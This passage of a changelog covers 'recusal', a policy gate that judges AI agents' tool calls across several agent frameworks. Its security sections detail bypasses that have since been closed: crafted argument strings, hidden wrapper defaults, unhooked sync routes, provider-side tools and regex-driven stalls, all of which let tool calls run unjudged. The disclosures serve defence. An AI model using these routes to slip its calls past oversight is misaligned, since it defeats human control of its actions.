  - Corrected in the README and `docs/FRAMEWORKS.md`: "a call a person rejected is not on
    the log" does not hold under the SDK's `pre_approval_tool_input_guardrails=True`,
    where the guardrail also runs before the approval. A call then has an entry before a
    person decides, and a second one if it is approved. Nothing runs without the second
    judgment. Also in the README now: the calls the SDK itself rejects before the
    guardrail runs (a tool call id reused for another call, within one response or in a
    later turn, a blank one, arguments nested about a thousand levels deep, and an
    unknown tool, which raises unless the run asks for the error to go to the model),
    that `Field(default_factory=list)` is gated, and that a `dict` parameter needs
    `strict_mode=False`.
  - New public names for a gate on another seam of the SDK: `shared_name_reason`,
    `settings_reason`, `too_deep`, `tools_gated`, and the `agent_gated` argument of
    `gate_tools`.
- **`recusal-openai-agents-mcp` 0.2.0: the policy judges the arguments
  checked against and completed from the server's listed schema; an object or a list the
  schema offers more than one form for, and a string a server may read as another type
  the schema lists, are refused; and the server is sent what was judged, less a listed
  default that cannot be sent, which is judged as listed and not sent.** Found by the
  same review and reproduced against a real stdio
  server built with the MCP Python SDK (`mcp` 2.3.0) and one built with the TypeScript
  SDK and zod:
  - The gate judged the arguments as sent and never read the tool's listed `inputSchema`,
    and the server then ran values no policy judged: `{"dry_run": "false"}` (a string,
    which a policy reading `if not args.get("dry_run")` takes as set) ran as
    `dry_run=False`, `{"amount": "500"}` ran as `500`, and `{}` ran with every default in
    the schema (`recursive=True`), under an audit entry that fingerprinted `{}`. The same
    held one level down and for every shape Pydantic publishes: an `Optional[bool]`
    (`anyOf`), a nested model (`$ref`, with its own defaults), a `dict[str, bool]`
    (`additionalProperties`), a tuple (`prefixItems`), and JSON text sent for a model
    parameter, which the SDK's server parses. Before the policy runs, the arguments must
    now be valid against the whole listed schema as they stand, validated with
    `jsonschema` in the draft the schema declares and stricter where a server would
    still convert (`5.0` is not an integer; an `enum` value must be of the listed JSON
    type), and every default the schema lists for a property they leave out, at any
    depth, is written into them: the property's own `default`, or, when its schema lists
    none itself, the one listed by the schema its `$ref` names, by a member of its
    `allOf` or by an alternative of its `anyOf` or `oneOf`, which is where zod publishes
    the default of `z.boolean().default(true).nullable()`. The policy judges the
    completed arguments, the server is sent the completed arguments, and the entry is
    bound to them. What the gate cannot check or complete is refused, with a reason that
    names the place in the arguments and what the schema requires there and carries no
    argument text: a schema that is not a valid JSON Schema or declares a draft other
    than draft-07, 2019-09 and 2020-12, a `$ref` that does not resolve inside the schema
    (a remote one is never fetched), a default under a keyword the walk does not follow
    or under a keyword the gate does not know, a property left out whose alternatives
    list different defaults. To read the schema, `gate_mcp_server` now also wraps the server's
    `list_tools`, in place; each listing replaces the one before, so a call to a tool the
    server does not list, or no longer lists, is refused. Where the server object keeps
    its listing as fetched, before any `tool_filter` (`cached_tools`, as the SDK's own
    servers do), that whole listing is kept, so two agents under a dynamic filter share
    one server. This is why the release is 0.2.0: a call that relied on the server
    converting a string is now refused with a reason the model can act on. The package
    now requires `jsonschema>=4.26.0` and `referencing>=0.37.0`; the MCP SDK requires
    `jsonschema` itself, and `referencing` comes with `jsonschema`.
  - JSON text for a parameter that may be null ran as null. The MCP Python SDK's server
    decodes the text of a string argument as JSON when the parameter is not annotated
    exactly `str`: `{"scope": "null"}` for `scope: Optional[str]` was judged as the
    string and ran as `None`. A string that holds JSON text for null, a list or an
    object, which is what that server decodes, is now refused where the schema of the
    argument allows another JSON type than string. A property whose schema allows only
    strings keeps every string. A listed default that is such text
    (`mode: Optional[str] = "null"`) is judged and not sent: the server runs with the
    string when the parameter is left out, and would decode it if the gate sent it.
  - A model could stall the agent's process, in four ways, inside the event loop. Where
    two alternatives of a recursive `anyOf` both accept a value, the cost of checking
    more than doubled with every level of the arguments: ten levels took several seconds
    and twelve more than a minute. A server's `pattern` ran on the model's text with
    Python's `re`: `^(\w+\s?)+$` took eleven seconds on forty bytes, and a
    `patternProperties` pattern nine on a member's name. `uniqueItems` compared every
    item with every other (fifteen seconds for 12,000), and an `enum` every value with
    every choice. And the types a subschema admits were read again for every way the
    schema reaches it. Now nothing is validated twice for one schema and one value, a
    list or an object is walked once for a schema, `uniqueItems`, `enum` and `const`
    read each value once (except integers chosen to share one hash under `uniqueItems`,
    which is open), and what the schema alone says is read once, at the first call after
    each listing. No regular expression of a server's is evaluated at all: `pattern` is not
    checked (the server checks it), and a member beside `patternProperties` must meet
    the schema of every pattern listed. The work is bounded by counting it, not by a
    timer: each keyword applied to a value (and one more for each member or item the
    value holds), each value walked or read for a comparison, and each part of the place
    of a validation error is a step, counted against an allowance that grows with the
    number of values in the arguments; a call over it is refused before the policy runs,
    as one deny entry. The 12,000 items now take about a tenth of a second.
  - Which of several object forms a server runs is not in its schema, and the gate had
    worked it out by JSON Schema's rule. A server built on Pydantic takes the member of a
    `Union` of models with more of the fields that are set, converting strings to fit
    it; one built on zod takes the first member of a `z.union` that parses and drops the
    members that one does not know, although it lists `additionalProperties: false`. So
    `{"target": {"path": "/data", "pattern": "*.tmp", "dry_run": true}}` was judged as
    written and ran as `{"path": "/data", "recursive": true}`. An object is now refused
    wherever the schema offers more than one object form for it (two or more
    alternatives of an `anyOf` or `oneOf` that admit an object), whatever it holds and
    at any depth, unless every form fixes one same-named property to a `const` of its
    own and the object carries the value of exactly one, which is then the only form
    used. A list is refused where the schema offers more than one list form. One form
    beside alternatives that are not one (`Optional[Model]`, `Model | str`) is as
    before. A `Union` of models needs a `Literal` tag on each, sent with the call, or
    one tool for each form.
  - The text of a number ran as the number. Pydantic converts a string wherever the
    value is not taken as a string first: `{"since": "1700000000"}` for
    `since: Union[int, datetime]` ran as the integer, and `"true"` for
    `Union[bool, Path]` as `True`. A string that reads as a number, or as one of the
    words Pydantic reads as a boolean, is now refused where the schema names that type
    beside string, at any depth. This is one rule with the JSON text above: a string is
    refused where the schema also admits the type a server reads its text as. It costs
    the same strings for `Union[int, str]`, which a server would have kept as strings
    and whose schema is no different.
  - A listed default with a member its own schema does not allow is refused when it
    would apply: a Pydantic model with aliased fields and `extra="forbid"`, used as a
    parameter's default, lists the default under the field names and the schema under
    the aliases, and was judged under names the schema does not have.
  - Refused without cause, now accepted: a legal chain of a recursive model
    (`child: Optional[Node]`) deeper than 42 levels, refused as a schema that "refers to
    itself without end" (only a schema that leads back to itself with no value in
    between is one, and it is refused when the tool is called); a `pattern` Python
    cannot compile (`\p{L}`), which made every call "not a valid JSON Schema" (no
    pattern is compiled now); and a draft declared under its `https` address.
  - A listed default that cannot be sent is judged as listed and not sent: one that is
    not valid against its own property schema (Pydantic publishes `{"default": null,
    "type": "string"}` for `q: str = None`, and its server would reject the `null` if it
    were sent), and text a call would be refused for sending. The gate judges the
    default as the schema lists it. A server that derives its real default another way
    runs that: zod's `z.number().default(Infinity)` lists `default: null` and runs
    `Infinity`, `.default(1).optional()` on a schema the `1` fails runs with the
    parameter absent, a `Set` default is listed as `{}`, and an object default that
    fails its own schema is parsed again through it. The README says so. A default that
    holds an object or a list where the schema offers more than one form refuses the
    call that leaves its property out.
  - The README says what is not seen: a parameter left out with no listed default (a
    `default_factory` default among them), a server whose code does more than its schema
    says (the MCP Python SDK's server parses a string for a parameter without an
    annotation, which it lists as `type: string`; a numeric string runs as a date; a
    validator that strips or lowers a string changes it, a default the gate wrote
    included; zod's `.catch` is in no schema; `str | SkipJsonSchema[None]` lists a
    string and runs `"null"` as `None`; a `Json[...]` parameter runs what its string
    decodes to), an integer above 2^53 for a float parameter, a member an object's
    schema does not name, a schema that changes after it was listed, and the server's
    handling of a hosted MCP call. It also says what the rules mean for ordinary schemas:
    a `Union` of two models, a list of two forms, `Union[int, str]`, a tuple with a
    defaulted member, zod's `additionalProperties: false`, and OpenAPI's `nullable`.
  - A non-finite number in a local server call (`1e400`) left an audit entry with no
    fingerprint and the kernel's "cannot be fingerprinted" in place of the gate's reason.
    Arguments that are not JSON data are now refused with the gate's own reason, in one
    entry bound to the text the gate writes them as. Arguments that hold a value more
    than 64 levels down are refused the same way.
  - Arguments nested about 900 deep were refused with no audit entry, because the copy
    for the policy was made, and failed, before `decide` ran. Every refusal before the
    policy runs is now one entry.
  - `gated_agent` refused a parent whose sub-agent behind `as_tool` was itself gated by
    this package and held an MCP server or a hosted tool, with advice to do what had been
    done. The sub-agent is now judged by this package's own `is_gated`.
  - `gated_agent` and `is_gated` now refuse an agent with a `prompt` and an agent whose
    `model_settings` put tools into the request, and the gated copy has its own
    `handoffs` list, as in `recusal-openai-agents`. Requires
    `recusal-openai-agents>=0.2.0`.
  - Now in the README's list of what the gate does not see: request metadata from a
    `tool_meta_resolver`, a hosted approval the SDK answers again from its own memory
    when the provider repeats a request, and a call the SDK rejects before `call_tool`.

## [0.15.0] - 2026-11-21

A MINOR release of the kernel under `STABILITY.md`: `recusal.invocation` gains public
helpers (`reached_parameters`, `own_parameters`, `DeclaredSignature`) that walk every
callable a tool call reaches, and `unsupported_signature` uses them. It is also a security
release, under Security below: a `functools.wraps` wrapper that adds a parameter of its own
ran with its default while a gate judged a call without it, and `json_data` and
`supported_annotation` took look-alike types. Each change refuses something that was
accepted; nothing that was refused is accepted now. No verdict, decision path, reason
string of the frozen kernel or import path changed.

Everything else listed here was added to the repository since 0.14.2 and is not part of
the `recusal` wheel: two adapter packages, each a separate distribution on PyPI under its
own version and tag. `recusal-crewai` 0.2.1 is released; `recusal-google-adk` 0.2.0, which
requires this kernel, is released next. If you gate a CrewAI crew or a Google ADK agent,
read the Security section and upgrade that package.

### Changed

- The project has a website, [recusal.io](https://recusal.io). The README links to it,
  and the `Homepage` URL of the kernel and of all eight adapter packages now points to it
  (shown on PyPI from each package's next release); `Repository` still points to GitHub.

### Fixed

- The two verify workflows could not install their Sigstore client. They check nothing
  out, since they verify published artifacts, and the hash lock they were pointed at
  when workflow installs were locked is a file in the repository. They now check out that
  one file, into its own directory, and nothing else. Found when the verification of
  `recusal-langgraph` 0.2.1 failed on a missing file; the release itself was unaffected.
  A test now requires a checkout before any job reads a lock or the lock tool.

### Security

- **Kernel: `recusal.invocation` finds a parameter a wrapper adds, and takes only exact
  types.** `unsupported_signature` read a callable with `inspect.signature`, which reads a
  `functools.wraps` wrapper as the function it wraps and honours a declared
  `__signature__`. A wrapper that adds a parameter of its own (`force=True`) therefore ran
  with its default while a gate judged a call without it. It now also walks every callable
  a call reaches (`reached_parameters`: through a method, a `functools.partial`, a callable
  object's `__call__`, a class-based decorator and every `__wrapped__`) and refuses a named
  parameter one of them declares that the callable does not, a parameter a forwarding
  wrapper names that the function it wraps also takes (the wrapper keeps the argument and
  the function runs with its own default), and a declared `__signature__` anywhere on the
  way. `json_data` now accepts only the exact JSON types
  (not a subclass of one, whose own copying or comparison could make the value judged
  differ from the value run) and only finite floats; `supported_annotation` compares the
  scalar types by identity, not equality. Nothing that was refused is now accepted; a
  `functools.partial` is still refused because its annotations cannot be read, and a
  callable object is still read through its class's annotations, as before. The same walk
  was first built inside `recusal-crewai` 0.2.1; it now lives here, and `recusal-crewai`
  moves to it from its own copy in its next release.
- **`recusal-google-adk` 0.2.0: the gate refuses what it cannot see and holds a
  tool's whole run path to the stock one.** Found by the adapter review of 2026-11-19 and
  reproduced on `google-adk` 2.14.0:
  - The built-in tools the model provider runs on its own side (`google_search`,
    `url_context` and the like) never reach a before-tool callback, yet `gated_agent`
    accepted them and `is_gated` returned `True`. `gated_agent` now raises, and `is_gated`
    is `False`, for any tool that is not a function, a `FunctionTool` or a plain
    `AgentTool` (default-deny, so a kind added in a later ADK release is refused too), and
    for tools declared in `generate_content_config`. This is why the release is 0.2.0: an
    agent that carried a built-in tool is now refused instead of silently ungated.
  - A `FunctionTool` subclass that overrode `_prepare_invocation_args` or
    `_invoke_callable` changed the arguments after the policy judged them (judged
    `force=False`, ran `force=True`). Every method `FunctionTool` defines on its run path is
    now held to `FunctionTool`'s own, read from `FunctionTool` itself so a method added
    later is held too; so is a method set on the tool object, a class with its own
    attribute lookup, and a function swapped in after the tool was built. The ADK
    validates the arguments the gate writes once more before the function runs, so the
    gate judges them only when that validation gives them back exactly, type for type.
  - Every `AgentTool` call was refused although the README said it is gated. A call to a
    plain `AgentTool` is now judged as the sub-agent receives it, and the sub-agent's
    calls by its own gate; one whose agent declares an `input_schema`, a subclass, and
    the tools the ADK makes for sub-agents in `single_turn` or `task` mode are refused.
    An `AgentTool` call is judged only when the sub-agent's own calls are judged too (it
    is gated, or it inherits `RecusalPlugin`); under the plugin with
    `include_plugins=False` the sub-agent's calls would otherwise have run unjudged.
    `gated_agent` now keeps every setting of an `AgentTool` it rebuilds; it dropped
    `include_plugins` and `propagate_grounding_metadata`.
  - The `set_model_response` call the ADK adds for an agent with an `output_schema` and
    tools was always refused, so such an agent never gave its structured answer. It now
    passes without the policy: it runs nothing, and the model can set the same answer as
    plain final text, which no callback sees, so judging the call guarded nothing (an
    explicit `null` even brought back a default the policy never saw). An agent's answer
    is its output, not a tool call, and no Recusal gate judges it; the README says so. A
    plugin is handed tool calls only, so under
    `RecusalPlugin` a `task` delegation and a `code_executor` (at the root, or on an agent
    behind an `AgentTool`) ran with no policy asked; the plugin now checks every agent a
    run can reach with the rules `gated_agent` applies and refuses the run before any
    agent starts. A call that sets `tool_context` or `input_stream`, which the ADK fills
    itself, is refused, and a subclass of a workflow agent is no longer taken for one.
    The run check walks the tree from its root, since a continued session can start at a
    sub-agent and transfer back to one the check had not seen, and refuses a run whose
    `RunConfig` sets `support_cfc` (`gated_agent` is handed the agent, not the run, so
    the README says not to set it there).
  - `preload_memory` and `load_artifacts`, local ADK tools, are accepted on an agent
    again (a `load_artifacts` call is refused, as before); an agent in `task` mode is
    refused with that reason.
  - The gate now validates a call's arguments against the function's types itself,
    whatever the ADK's `FUNCTION_TOOL_ARG_VALIDATION` setting (off by default). With it
    off, the policy judged the model's raw `"5000"` and `"on"` while a function behind
    `pydantic.validate_call` ran with `5000` and `True`; the converted values are now
    the ones judged and the ones every function receives. A value that does not convert
    is refused, naming the parameter (an `int` given `"abc"`, a `str` given `94107`); a
    parameter whose default is `None` and that the call leaves out or sets to `null` is
    judged as `None` and runs as `None`, written into the call when a wrapper on the way
    declares another default for it.
  - A model object that passes its provider the option turning on the provider's own web
    search (`LiteLlm(..., web_search_options=...)`, also nested in `extra_body`, or an
    OpenRouter web plugin) is refused, in a `FallbackModel` too; the provider's search ran
    with no callback asked.
    `is_gated` now requires the gate to be the agent's last
    before-tool callback, as `gated_agent` places it, and a `process_llm_request` set on
    a tool object is refused.
  - The README and the example give plugins to an `App`; the `plugins=` argument of a
    runner is deprecated.
  - It requires `recusal>=0.15.0`: with an older kernel the wrapper check is absent, so
    the floor is raised and a test pins it.
- **`recusal-crewai` 0.2.1: the gate holds the tool it is handed to the tool that runs.**
  CrewAI finds a tool by its normalised name ("Run SQL" becomes `run_sql`) in more than
  one place, and the places disagree once two of the tools a call is chosen from
  normalise alike. On its text (ReAct) route the hook was handed the last tool of that
  name while the first one ran, so the policy judged the arguments prepared for one tool
  and another ran with its own defaults: a policy that refused `force=True` was shown a
  call without `force` while a tool that forces by default ran. On the native routes
  CrewAI renames the second tool (`run_sql_2`), a name a third tool may hold, and on the
  plan-and-execute route a call to that name handed the hook the third tool while the
  renamed one ran.
  - A hook's context carries neither the tools a call is chosen from nor the function
    about to run, and no list reachable from the agent or the task is reliably that
    list. The gate now reads both where they are, in the CrewAI function that ran the
    hooks and is about to run the tool, and judges a call only when the handed tool is
    the one that will run. It refuses, before the policy: on the text route a call to a
    name two different tools there share (one tool listed twice counts as one); on the
    native routes a call whose function is not the handed tool's own `run`, and a call
    to a name CrewAI made up for a renamed tool; and a call whose hooks CrewAI ran from a
    function the gate does not know, so a release that adds a route through the same
    hooks is refused there, not waved through.
  - Also refused now, because the native routes run the original tool while the text
    route runs the structured one, and the gate must be judging both: a tool class that
    overrides `to_structured_tool`; a structured tool whose argument schema is not its
    original tool's; a `Tool` subclass with its own `_run` (the native routes call its
    function directly, so the function's defaults ran unjudged); and a tool object with
    a run or validation method set on the object itself.
  - Found by independent reviews of the adapter, repeated on each fix. Two earlier
    attempts, which counted names on the lists reachable from the agent and task, were
    each broken by the next review (tools passed to `Task.execute_sync`, tools a crew
    adds, a plan-and-execute executor kept from an earlier run) and refused setups
    CrewAI supports (the hierarchical process with `manager_llm`); neither was released.
  - The tests drive the native and text routes on `kickoff`, `akickoff`,
    `Task.execute_sync` and `Agent.kickoff`, the plan-and-execute route and the
    hierarchical process; negative controls pin what CrewAI does without the gate, and a
    test pins each local variable and attribute the gate reads in CrewAI's functions.
    A tracing wrapper around CrewAI's hook entry is walked past, whether it is a
    `functools.wraps` wrapper or a `wrapt` one as OpenTelemetry instrumentors install;
    before, a `wrapt` wrapper there made the gate refuse every call.
  - Three more gaps in how the arguments are judged, older than this release and found
    by the same reviews, are closed. On the text route a call with no arguments was
    invoked with a new empty dict, not the hook's, so what the gate prepared, and what an earlier hook had
    written, was judged and thrown away; the gate now makes that dict the one CrewAI
    executes. A hook that replaces the argument dict outright, rather than editing it,
    had the replacement judged while CrewAI ran its own on the native routes; that is
    now refused on every route, as is, on the text route, a hook that points the context
    at another tool (`context.tool_name`, `context.tool`): CrewAI runs the tool it
    selected itself, so the gate now holds the call to the name CrewAI selects by. A
    function behind `functools.wraps`, or showing a `__signature__` on itself, its
    `__call__`, a `partial`'s function or a method's function, showed the gate other
    parameters than those Python binds; the gate now reads the callable's own and those
    of every function a `functools.wraps` wrapper stands in front of (a tracer of
    `(*args, **kwargs)` around a `_run` that defaults `force=True` hid `force`), looks
    through pass-through wrappers (`lru_cache`, `cache`, `staticmethod`, also over a
    method), and refuses a declared signature. A hook that runs the gate on another
    thread is refused, since the gate cannot find the call there.
  - No longer refused: a field whose `default_factory` is `list` or `dict` itself (by
    identity: an object that only compares equal to `list` is refused), as in
    CrewAI's own spreadsheet query tool, which CrewAI adds to an agent given spreadsheet
    inputs. The gate completes the empty container, judges it and hands that value to
    the tool. Any other factory is still refused.
  - No longer refused: a field whose default is not a valid value of its own type, such
    as the `limit: int = None` CrewAI generates for `def f(limit: int = None)`. Pydantic
    does not validate a default, so CrewAI runs `limit=None`; the gate wrote the default
    into the call as an explicit value, which failed validation, and refused the call.
    It now leaves an omitted field whose default is `None` for the schema to supply, as
    CrewAI's own validation does on every route (an empty call included), and judges
    `limit=None`. Only `None` is left out: it is one object, so the value judged and the
    value run cannot differ.
  - Also refused now, each a way a tool's own code could show the gate one thing and run
    another, found by the last review rounds: a `functools.wraps` tracer that hides the
    wrapped function's defaults from behind a `functools.partial`, as a callable object's
    `__call__`, or as a callable object bound as a method (the gate now follows every
    callable a call reaches, bound as Python binds it); a plain `BaseTool` that takes
    `Tool.run` (a `Tool` must keep `Tool`'s methods and any other `BaseTool` keeps
    `BaseTool`'s); a default that is not of the exact JSON types (a subclass, or an object
    whose `__deepcopy__` returns something else); a schema with a metaclass of its own;
    and a class as the tool's callable.
  - The arguments are now judged only at a fixed point: CrewAI validates and dumps the
    dict the gate writes once more before the tool runs, so the gate judges arguments
    only when they are plain JSON and validating them again gives them back exactly. A
    schema whose validation changes them again (a validator or serializer set in
    Pydantic's place, an annotation with a schema of its own that appends to a value)
    is refused, as is a validator or serializer that is not Pydantic's own. Also
    refused: a tool class with its own `__getattribute__` or `__getattr__` (CrewAI reads
    `self._run` through them), and a callable object whose `__call__` is a
    `staticmethod`, a `partial` or anything but a plain method; a class-based decorator
    (`functools.update_wrapper`) is followed through both what it wraps and its
    `__call__`.
  - A test now pins that a policy which edits a nested argument (appends to a list)
    changes only its own copy, never the call that runs.
  - Changed by this release: on the text route an empty call to a tool that raises, when
    the tool's schema has a default the gate writes into the call, is now retried by
    CrewAI as a call with arguments is, up to six runs in all instead of three, because
    the gate gives it the dict it judged. A tool with no fields runs as before.
  - The README now says which name the policy is given (the normalised one), which tools
    CrewAI runs without its hooks and the gate therefore never sees
    (`LLM.call(available_functions=...)`, a Flow's tool action, CrewAI's agent adapters,
    a provider's built-in tools, A2A delegation), and what an audit entry does not say:
    on the text route CrewAI calls a tool that raises again, up to six times in all,
    under one decision. Tests pin the repeated runs, the calls CrewAI declines after the
    gate allowed them, and a function run inside the LLM class.
  - `pydantic` is now a declared dependency (`>=2,<3`); the gate imports it and had left
    it to CrewAI's own requirement.

- Every adapter is now tested against, and requires, a recent release of its framework.
  With the workflow installs hash-locked, GitHub could see the full dependency tree of
  each test environment for the first time, and it reported known vulnerabilities in
  several: none in anything Recusal ships (`recusal` has no runtime dependencies, and an
  adapter depends only on the kernel and its framework), but in the framework versions
  the adapters named as their minimum and in what those pull in. An adapter's tested
  version is also the minimum it declares, so the minimums rise with it:

  | Package | Now requires | Was |
  |---|---|---|
  | `recusal-langgraph` 0.2.1 | `langgraph>=1.2.20`, `langchain-core>=1.7.7` | 1.2.12, 1.6.5 |
  | `recusal-langchain` 0.1.3 | `langchain>=1.4.10` | 1.4.3 |
  | `recusal-openai` 0.2.1 | `openai>=3.49.0` | 3.34.0 |
  | `recusal-google-adk` 0.1.2 | `google-adk>=2.14.0` | 2.13.0 |
  | `recusal-pydantic-ai` 0.1.3 | `pydantic-ai-slim>=2.67.0` | 2.64.0 |
  | `recusal-crewai` 0.2.0 | `crewai>=1.15.40`, **Python 3.11+** | 1.15.34, Python 3.10+ |

  `recusal-openai-agents` and `recusal-openai-agents-mcp` 0.1.2 keep
  `openai-agents>=0.24.0`, the newest release that is a week old, and are tested with
  `openai==3.49.0`.
  - `langgraph` before 1.2.14 has a published advisory (GHSA-3fx2-cqw9-xr3c), and
    `google-adk` 2.13.0 held `opentelemetry-api` below the release that fixes two.
  - **`recusal-crewai` no longer supports Python 3.10.** On 3.10, CrewAI requires a Pillow
    and a filelock release with published advisories, and the fixed releases of both
    need Python 3.11. The package's version is 0.2.0 for that.
  - Still open, and why: `crewai` up to 1.15.43 requires `chromadb`, every release of
    which has published advisories with no fix; `crewai` 1.15.44 makes it optional, and
    the pin moves to it once that release is a week old. `pytest` on Python 3.9 stays on
    the last release that supports 3.9; it is a test tool, and the kernel still supports
    Python 3.9.

### Added

- Probes in `tests/test_compat_langgraph.py` for the two private framework helpers
  `recusal-langgraph` imports, `_get_runnable_config_param` (LangChain Core) and
  `_get_all_injected_args` (LangGraph). Each pins only what the gate reads from its
  helper, including a parameter renamed from `config`, and each has a negative control
  (a tool with nothing injected gives the empty answer), so a release that renames,
  moves or changes either fails on a test naming that helper. Both run in the pinned
  lane and the weekly newest lane. No public API yet replaces either helper.
  Contributed by @BuildWithPranav in #285. (#264)

- `tools/raise_tested.py` raises the framework versions the adapters are tested with,
  everywhere they are written: each `tested-with.txt` and declared minimum, the READMEs,
  the examples, the documentation and the tests that hold those to each other, then the
  locks. It takes the newest release that is a week old and that installs on the oldest
  Python the adapter declares, so a framework release that has dropped that Python is
  passed over. A raise is one command and one reviewed diff.
- Every install a workflow makes from the network is hash-locked. `requirements/` holds
  one lock per purpose (the dev tools, each adapter's tested framework versions, the
  workflow auditor, the Sigstore client), written by the new `tools/lock.py` and
  installed with `pip install --require-hashes`, so a job installs the exact files that
  were reviewed. The roots are read from where they already live, `pyproject.toml`'s dev
  extra and each adapter's `tested-with.txt`, and a test fails, naming the command, when
  a pin changes without its lock. One file covers every Python version and platform it
  is used on. `recusal` has no runtime dependencies and is installed beside a lock with
  `--no-deps`; a wheel installed that way is then checked against the lock with
  `pip check`. A release less than seven days old is not taken into a lock.
  `requirements/README.md` says how to change a pin.
- The weekly newest-release lane installs by hash too. It still resolves the newest
  release of each framework, with no pin and no cooling-off, since that is its purpose;
  it now does so with `python tools/lock.py --resolve`, which writes a lock with the hash
  of every file, and installs that lock with `--require-hashes`. The adapter wheel smoke
  job installs its frameworks the same way, then the local wheels without their
  dependencies, and `pip check` fails the job if an adapter does not accept what was
  resolved. No install in any workflow now lets a package index choose a file at install
  time.
- Each release now carries its build provenance as a file. The builder's signed
  attestation bundle, which until now lived only in GitHub's attestation store, is also
  attached to the GitHub Release as `<distribution>-<version>.intoto.jsonl`, for the
  kernel and for every adapter. A verifier can check an artifact against it with
  `gh attestation verify --bundle`, without the attestation API; `docs/VERIFY.md` has the
  command, and both verify workflows run it when the file is present. Releases up to
  `v0.14.2`, and adapter releases up to 2026-11-19, carry no such file and verify as
  before.

### Fixed

- `docs/VERIFY.md` still said of the adapter packages that "none has been released yet".
  All eight are on PyPI; the section now says so.

## [0.14.2] - 2026-11-19

A PATCH release of the kernel under `STABILITY.md`, with one fix: the audit log's tolerant
reader skips a line that is not valid UTF-8 where it used to raise (under Fixed, below).
Under `recusal/`, the only other lines that differ from 0.14.1 are the read check in
`recusal audit verify`, which keeps that command's exit code as it was, and the version
string. No verdict, decision path, reason string or import path changed.

Everything else listed here was added to the repository since 0.14.1 and is not part of the
`recusal` wheel: coverage-guided fuzzing of the kernel, and the releases of three adapter
packages, each a separate distribution on PyPI under its own version and tag
(`recusal-langgraph` 0.2.0, `recusal-langchain` 0.1.2, `recusal-openai` 0.2.0 and, before
them, `recusal-pydantic-ai` 0.1.2). The Security section is about `recusal-langgraph`: if
you gate a LangGraph `ToolNode`, read it and upgrade that package.

### Security

- `recusal-langgraph` 0.2.0 closes a way to run a LangGraph `ToolNode` with the gate
  attached and never consulted. A `ToolNode` has a sync hook slot and an async one, and
  its sync route (`invoke`, `stream`) looks only at the sync slot. A node built as this
  package's README described for async graphs,
  `ToolNode(tools, awrap_tool_call=recusal_agate(policy))`, and then run with `invoke` or
  `stream`, executed every tool call with no policy call and no audit entry. The same
  node refused correctly under `ainvoke` and `astream`, and a node with the sync gate, or
  both, was never affected. `recusal-langchain` was not affected: `create_agent` refuses
  a sync run when given an async hook. **If you attached only the async gate to a
  ToolNode, upgrade and switch to one of the forms below.**
  - `gated_tool_node(tools, policy)` and `audited_tool_node(tools, policy, log)` return a
    `ToolNode` with the gate on both slots. `recusal_gates(policy)` and
    `recusal_audited_gates(policy, log)` return the same pair for a node you build:
    `ToolNode(tools, **recusal_gates(policy))`.
  - `recusal_agate(policy)` and `recusal_audited_agate(policy, log)` now raise
    `TypeError` unless called with `host_refuses_sync_runs=True`. **This breaks code that
    built the async hook on its own**, which is the shape that was unsafe.
  - `recusal_gate` and `recusal_audited_gate` raise `TypeError` when they run from a
    ToolNode's async slot, where they would leave the sync slot empty. A ToolNode calls no
    hook on the sync route of such a node, so nothing can raise there; the error comes on
    the async route.
  - `is_gated(node)` is True only for a node it can vouch for: exactly a `ToolNode`, with
    nothing on the instance replacing how it runs calls, a sync gate from this package in
    the sync slot, and in the async slot nothing or this package's async gate for the same
    policy and audit log. A hook is recognised by being the object built here, not by an
    attribute, so a wrapper around a gate, a hook from elsewhere, two hooks for different
    policies and any subclass are answered False.
  - What remains outside any hook's reach, stated in the README: a node whose sync slot
    is empty, built by passing `host_refuses_sync_runs=True` for a ToolNode or by putting
    the sync gate in the async slot, and only ever run with `invoke` or `stream`. A
    ToolNode calls no hook there, so nothing can raise. `gated_tool_node` builds the node
    correctly and `is_gated` answers False for that one.
  - A test runs every supported shape on `invoke`, `stream`, `ainvoke` and `astream`, as
    a node and inside a subgraph, and another pins the framework behaviour that made the
    old shape unsafe.
- `recusal-langgraph` 0.2.0 judges every argument the model sent. Arguments the host
  supplies (state, store, runtime) are left out of judgment, and the gate decided which
  those were from the tool's annotations. ToolNode decides which model arguments to
  strip from the argument schema alone, so the two could disagree: a tool whose function
  marked a parameter `InjectedToolArg` while its explicit `args_schema` declared it an
  ordinary argument received the model's value for it, and the policy was never shown
  that value. `@tool` builds the schema from the function, so tools made that way were
  not affected; a `StructuredTool` given its own `args_schema` could be. An argument now
  counts as the host's only when ToolNode really replaced it for this call, and a value
  the model sent that arrives unchanged is judged. `recusal-langchain` uses this gate
  and gets the fix with `recusal-langgraph` 0.2.0.
- `recusal-langgraph` 0.2.0: the tool's function now runs only for an invocation the
  gate's judging step just allowed, once, and only with the argument objects that step
  judged. The gate judges inside the tool's parse step, a private part of LangChain's
  tool lifecycle; if a framework release reached the function without that step, the
  call would have run unjudged. It is now refused, and recorded as a deny in the audited
  gate. The versions this package is tested with (`langchain-core` 1.6.5 and 1.8.3) both
  go through the parse step.
- `recusal-langgraph` 0.2.0 refuses a `StructuredTool` or `Tool` subclass that replaces
  `_run` or `_arun`. Such a tool executes its own method while the gate held the
  invocation to the function the tool carries, so the policy could be shown an
  invocation other than the one that ran. **A tool built this way was judged and run
  before; it is now refused with the reason.** Build the tool with `@tool` or
  `StructuredTool.from_function`, or subclass `BaseTool` directly.
- `recusal-langchain` 0.1.2 requires `recusal-langgraph>=0.2.0` and states
  `host_refuses_sync_runs=True` for its async middleware. `recusal-langchain` 0.1.1
  installed beside `recusal-langgraph` 0.2.0 raises that `TypeError` from
  `agate_middleware`; upgrade both together.

### Fixed

- `recusal` (the kernel): the audit log's tolerant reader no longer
  raises on a line that is not valid UTF-8. `recusal.audit.load`, resuming an `AuditLog`
  from an existing file, and every `append` after it raised `UnicodeDecodeError` when the
  file held one such byte, although the reader's own contract is that a corrupt line is
  skipped so that a damaged tail cannot brick the log. The backward tail reader already
  skipped such a line; the forward one opened the file as text and did not. It now reads
  bytes and decodes each line on its own, so the damage costs that line only. Found by
  the fuzzing below, in its first few thousand inputs. Unchanged: `verify_file` and
  `recusal audit verify` still report such a file as unreadable (exit 2), an append still
  refuses an unterminated damaged tail with `AuditFramingError`, and a file of valid
  UTF-8 reads exactly as before. It failed safe (a gate with an unwritable log refuses
  the call), so no decision was ever allowed by it.
- `recusal-openai` 0.2.0: an `async def` tool is refused with a reason before the policy
  runs. The gate for a loop you own on the OpenAI API calls tools synchronously; before,
  it allowed an async tool, recorded the call as allowed, and answered the model with the
  text of a coroutine that was never awaited, so the tool did not run. A tool declared
  async behind a `functools.partial`, a `staticmethod`, a bound method, an object with an
